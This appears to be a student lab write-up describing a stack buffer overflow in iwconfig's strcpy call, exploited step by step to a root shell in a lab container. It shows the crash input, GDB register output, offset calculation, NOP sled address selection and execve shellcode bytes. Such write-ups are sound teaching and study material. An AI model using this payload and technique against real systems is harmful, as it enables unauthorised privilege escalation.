

# First Thought

As we learned from the lecture, a buffer overflow can occur when a program processes user input using unsafe functions, like `strcpy`, without checking the size of the destination buffer. Keeping that in mind, I searched the source code for `strcpy` to see if there was anything useful.

# Identifying the Vulnerable strcpy Call

Using the command `grep -n -C 3 "strcpy" iwconfig.c`, I searched for the  `strcpy` function. Two calls were found. The second one (line 885) is protected, as the comment already indicates. However, the first call (line 70) is vulnerable. The program takes user input (`ifname`) and copies it directly into the `ifr_name` field of the `ifr` structure. Because `ifr_name` has a fixed size and `strcpy` performs no bounds checking , this is where I started trying to trigger a buffer overflow.


Using the command helped us  quicker find what we were looking for:
```
user@d19744e0d4f8:/workdir$ grep -n -C 10 "strcpy" iwconfig.c
60-
61-  memset((char *) info, 0, sizeof(struct wireless_info));
62-
63-  /* Get wireless name */
64-  if(iw_get_ext(skfd, ifname, SIOCGIWNAME, &wrq) < 0)
65-    {
66-      /* If no wireless name : no wireless extensions */
67-      /* But let's check if the interface exists at all */
68-      struct ifreq ifr;
69-
70:      strcpy(ifr.ifr_name, ifname);
71-      if(ioctl(skfd, SIOCGIFFLAGS, &ifr) < 0)
72-     return(-ENODEV);
73-      else
74-     return(-ENOTSUP);
75-    }
76-  else
77-    {
78-      strncpy(info->name, wrq.u.name, IFNAMSIZ);
79-      info->name[IFNAMSIZ] = '\0';
80-    }
--
875-
876-            /* Check the size of what the user passed us to avoid
877-             * buffer overflows */
878-            if(strlen(args[i]) > IW_ESSID_MAX_SIZE)
879-              ABORT_ARG_SIZE("Set ESSID", SIOCSIWESSID, IW_ESSID_MAX_SIZE);
880-            else
881-              {
882-                int         temp;
883-
884-                wrq.u.essid.flags = 1;
885:                strcpy(essid, args[i]);     /* Size checked, all clear */
886-
887-                /* Check for ESSID index */
888-                if(((i+1) < count) &&
889-                   (sscanf(args[i+1], "[%i]", &temp) == 1) &&
890-                   (temp > 0) && (temp < IW_ENCODE_INDEX))
891-                  {
892-                    wrq.u.essid.flags = temp;
893-                    ++i;
894-                  }
895-              }
```




# 


To confirm the vulnerability, I ran the program passing a string of 100 junk 'A' characters as an argument using the command `iwconfig $(python3 -c 'print("A" * 100)')` and it resulted in the program crashing immediately with a Segmentation fault message. This proves that `strcpy` copied data beyond the bounds of the local buffer and indeed we end up with a buffer overflow, corrupting the stack and overwriting the return address

As seen in the terminal output below, the execution results in an immediate crash:
```
user@d19744e0d4f8:/workdir$ iwconfig $(python3 -c 'print("A" * 100)')
Segmentation fault
```

# Hijacking the Instruction Pointer (EIP)

To determine whether I could control  where the EIP is pointing, I ran the program inside the debugger (GDB) with the same payload of 100 junk 'A' characters. When the program crashed, I checked the state of the registers using the `info registers` command. As clearly shown below, the EIP  register, which points to the next instruction to be executed, had been replaced with the value `0x41414141` ('AAAA' in hex). This confirms that the input data overwrote the saved return address on the stack, giving me full control of execution.


Clearly shown in the output below the EIP changed:
```
user@d19744e0d4f8:/workdir$ gdb iwconfig
...
Stuff
...
(gdb) run $(python3 -c 'print("A" * 100)')

Starting program: /usr/sbin/iwconfig $(python3 -c 'print("A" * 100)')
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/i386-linux-gnu/libthread_db.so.1".

Program received signal SIGSEGV, Segmentation fault.
0x41414141 in ?? ()

(gdb) info registers eip
eip            0x41414141          0x41414141
```


# Finding the Offset 


To find how much bytes is needed to reach EIP is by doingn trial and error for example we can simply run `iwconfig $(python3 -c 'print("A" * 50 + "B" * 25 + "C" * 25)')` to determine  which byte it reaches the EIP, retrying the command with different numbers to eventually find what we are looking for.  

But I wanted to use a smarter approach to find with absolute precision how many bytes are needed to reach EIP, I analyzed the get_info function with the command `objdump -d /sbin/iwconfig | less`.

After typing `/get_info` to go to the function containing the strpy I located the call at address `0x8049727`. Exactly before it (at 0x8049723), the instruction lea `-0x48(%ebp),%eax` loads the address of the local buffer. The value `0x48` in decimal equals 72. Therefore, the payload must fill 72 bytes up to the EBP, plus 4 bytes to overwrite EBP itself. So, the exact offset to EIP is $72 + 4 = 76 \text{ bytes}$.



```
user@d19744e0d4f8:/workdir$ objdump -d /sbin/iwconfig | less
...
stuff
...
:/get_info

080496db <get_info>:
 80496db:       55                      push   %ebp
 80496dc:       89 e5                   mov    %esp,%ebp
 80496de:       53                      push   %ebx
 80496df:       83 ec 44                sub    $0x44,%esp
 ....
 ....
 ....
 8049727:       e8 74 fa ff ff          call   80491a0 <strcpy@plt>   <---- the call
 804972c:       83 c4 10                add    $0x10,%esp
 804972f:       83 ec 04                sub    $0x4,%esp
 8049723:       8d 45 b8                lea    -0x48(%ebp),%eax    <------
 8049735:       50                      push   %eax
```


# Finding the Return Address and NOP Sled


I created a dummy payload of the same size: 76 bytes of padding + 4 bytes for EIP + 1000 bytes of NOP sled (\x90) using the command ` python3 -c 'import sys; sys.stdout.buffer.write(b"A"*76 + b"BBBB" + b"\x90"*1000 )' > dummy_payload ` that makes a dummy payload. 
Running the program in GDB with this payload using `run "$(cat dummy_payload)" `, I examined memory at the location pointed to by the ESP using  `x/30wx $esp`. 
I located the NOP sled and selected a memory address at in its center, `0xffffcda0`. By doing this, I ensured that the EIP would redirect execution straight into the NOP sled located on the stack and slide down the stack and into the shellcode once when i add it.


>**Note on Address Selection:** Firstly I selected this address `0xffffce00` but as you can see it containes a null byte (\x00), 
> that made the strcpy to read a null byte and made it to terminate prematurely and the exploit didnt work correctly
 

```
user@d19744e0d4f8:/workdir$ python3 -c 'import sys; sys.stdout.buffer.write(b"A"*76 + b"BBBB" + b"\x90"*1000 )' > dummy_payload
user@d19744e0d4f8:/workdir$ gdb iwconfig
...
...
(gdb) run "$(cat dummy_payload)"
Starting program: /usr/sbin/iwconfig "$(cat dummy_payload)"
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/i386-linux-gnu/libthread_db.so.1".

Program received signal SIGSEGV, Segmentation fault.
0x42424242 in ?? ()
(gdb) x/30wx $esp
0xffffcda0:     0x90909090      0x90909090      0x90909090      0x90909090
0xffffcdb0:     0x90909090      0x90909090      0x90909090      0x90909090
0xffffcdc0:     0x90909090      0x90909090      0x90909090      0x90909090
0xffffcdd0:     0x90909090      0x90909090      0x90909090      0x90909090
0xffffcde0:     0x90909090      0x90909090      0x90909090      0x90909090
0xffffcdf0:     0x90909090      0x90909090      0x90909090      0x90909090
0xffffce00:     0x90909090      0x90909090      0x90909090      0x90909090
0xffffce10:     0x90909090      0x90909090

```



# Final Exploitation and Root Shell

For the final stage, I used the same shellcode used in the lecture. This shellcode executes `/bin//sh` via `execve` system call, and if it returns, it exits cleanly.

```python
shellcode = b"\x31\xc0\x50\x68\x2f\x2f\x73" + \
            b"\x68\x68\x2f\x62\x69\x6e\x89" + \
            b"\xe3\x89\xc1\x89\xc2\xb0\x0b" + \
            b"\xcd\x80\x31\xc0\x40\xcd\x80"
```

After what i have learned so far I made the complete `exploit.py` script to generate the final payload and passed it as an argument to the  `iwconfig`.I used the command `python3 /exploit.py > payload ` to write the generated bytes into a file.
Then i run iwconfig with the payload as the input ``iwconfig `cat payload` ``.

After that the exploit executed successfully: the overflow overwrote the return address, redirected execution into the NOP sled, and then reached the shellcode. As a result, a root shell was spawned, confirming successful privilege escalation.

```
user@d819d478b7a7:/workdir$ python3 /exploit.py > payload 
user@d819d478b7a7:/workdir$ iwconfig `cat payload`
# whoami
root
```

